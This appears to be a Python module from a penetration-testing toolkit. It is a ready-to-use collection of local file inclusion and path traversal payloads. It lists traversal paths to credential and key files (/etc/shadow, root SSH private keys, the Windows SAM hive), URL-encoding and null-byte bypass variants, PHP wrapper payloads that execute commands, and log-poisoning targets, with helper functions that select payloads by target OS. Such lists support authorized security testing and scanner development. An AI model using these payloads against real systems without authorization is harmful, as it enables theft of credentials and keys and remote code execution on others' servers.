"""
LFI/Path Traversal Standard Payloads - Elite Arsenal

Author: V-8 Security Research Team
"""

from typing import List


LINUX_FILES: List[str] = [
    # System files
    "../../../etc/passwd",
    "../../../etc/shadow",
    "../../../etc/hosts",
    "../../../etc/hostname",
    "../../../etc/issue",
    "../../../etc/motd",
    "../../../etc/group",
    "../../../etc/resolv.conf",
    "../../../etc/crontab",
    "../../../etc/ssh/sshd_config",
    "../../../etc/mysql/my.cnf",
    "../../../etc/apache2/apache2.conf",
    "../../../etc/nginx/nginx.conf",
    "../../../etc/vsftpd.conf",
    "../../../root/.bash_history",
    "../../../root/.ssh/id_rsa",
    "../../../root/.ssh/id_rsa.pub",
    "../../../root/.ssh/authorized_keys",
    "../../../home/*/.bash_history",
    "../../../home/*/.ssh/id_rsa",
    "../../../var/log/apache2/access.log",
    "../../../var/log/apache2/error.log",
    "../../../var/log/nginx/access.log",
    "../../../var/log/nginx/error.log",
    "../../../var/log/auth.log",
    "../../../var/log/syslog",
    "../../../var/log/messages",
    "../../../proc/self/environ",
    "../../../proc/self/cmdline",
    "../../../proc/self/fd/0",
    "../../../proc/self/fd/1",
    "../../../proc/self/fd/2",
    "../../../proc/version",
    "../../../proc/cpuinfo",
]

WINDOWS_FILES: List[str] = [
    "..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\windows\\system.ini",
    "..\\..\\..\\windows\\system32\\config\\sam",
    "..\\..\\..\\windows\\system32\\config\\system",
    "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "..\\..\\..\\inetpub\\logs\\logfiles",
    "..\\..\\..\\xampp\\apache\\logs\\access.log",
    "..\\..\\..\\xampp\\apache\\logs\\error.log",
    "C:\\windows\\win.ini",
    "C:\\windows\\system.ini",
    "C:\\boot.ini",
    "C:\\inetpub\\wwwroot\\web.config",
]

ENCODING_BYPASS: List[str] = [
    # URL encoding
    "..%2f..%2f..%2fetc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    
    # Double encoding
    "..%252f..%252f..%252fetc/passwd",
    "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    
    # UTF-8 encoding
    "..%c0%af..%c0%af..%c0%afetc/passwd",
    "..%c1%9c..%c1%9c..%c1%9cetc/passwd",
    
    # Overlong UTF-8
    "..%c0%2f..%c0%2f..%c0%2fetc/passwd",
    
    # Mixed
    "....//....//....//etc/passwd",
    "..../....//....//etc/passwd",
    "....\\\\....\\\\....\\\\etc/passwd",
    
    # Null byte (old PHP)
    "../../../etc/passwd%00",
    "../../../etc/passwd%00.jpg",
    "../../../etc/passwd%00.png",
    "../../../etc/passwd\x00.jpg",
]

PHP_WRAPPERS: List[str] = [
    # php://filter
    "php://filter/read=convert.base64-encode/resource=/etc/passwd",
    "php://filter/read=string.rot13/resource=/etc/passwd",
    "php://filter/convert.iconv.utf-8.utf-16/resource=/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode/resource=config.php",
    
    # php://input (POST data)
    "php://input",
    
    # php://data
    "data://text/plain,<?php system('id'); ?>",
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==",
    
    # expect://
    "expect://id",
    "expect://whoami",
    
    # zip://
    "zip://malicious.zip%23shell.php",
    "phar://malicious.phar/shell.php",
    
    # file://
    "file:///etc/passwd",
    "file://C:/windows/win.ini",
]

LOG_POISONING: List[str] = [
    "/var/log/apache/access.log",
    "/var/log/apache/error.log",
    "/var/log/apache2/access.log",
    "/var/log/apache2/error.log",
    "/var/log/httpd/access_log",
    "/var/log/httpd/error_log",
    "/var/log/nginx/access.log",
    "/var/log/nginx/error.log",
    "/var/log/vsftpd.log",
    "/var/log/sshd.log",
    "/var/log/mail.log",
    "/var/mail/www-data",
    "/proc/self/environ",
    "/proc/self/fd/0",
]


def get_all_payloads() -> List[str]:
    return LINUX_FILES + WINDOWS_FILES + ENCODING_BYPASS + PHP_WRAPPERS + LOG_POISONING


def get_by_target(target: str) -> List[str]:
    if target.lower() == "linux":
        return LINUX_FILES + ENCODING_BYPASS + PHP_WRAPPERS
    elif target.lower() == "windows":
        return WINDOWS_FILES + ENCODING_BYPASS
    return get_all_payloads()


__all__ = ['LINUX_FILES', 'WINDOWS_FILES', 'ENCODING_BYPASS', 'PHP_WRAPPERS', 'LOG_POISONING', 'get_all_payloads', 'get_by_target']
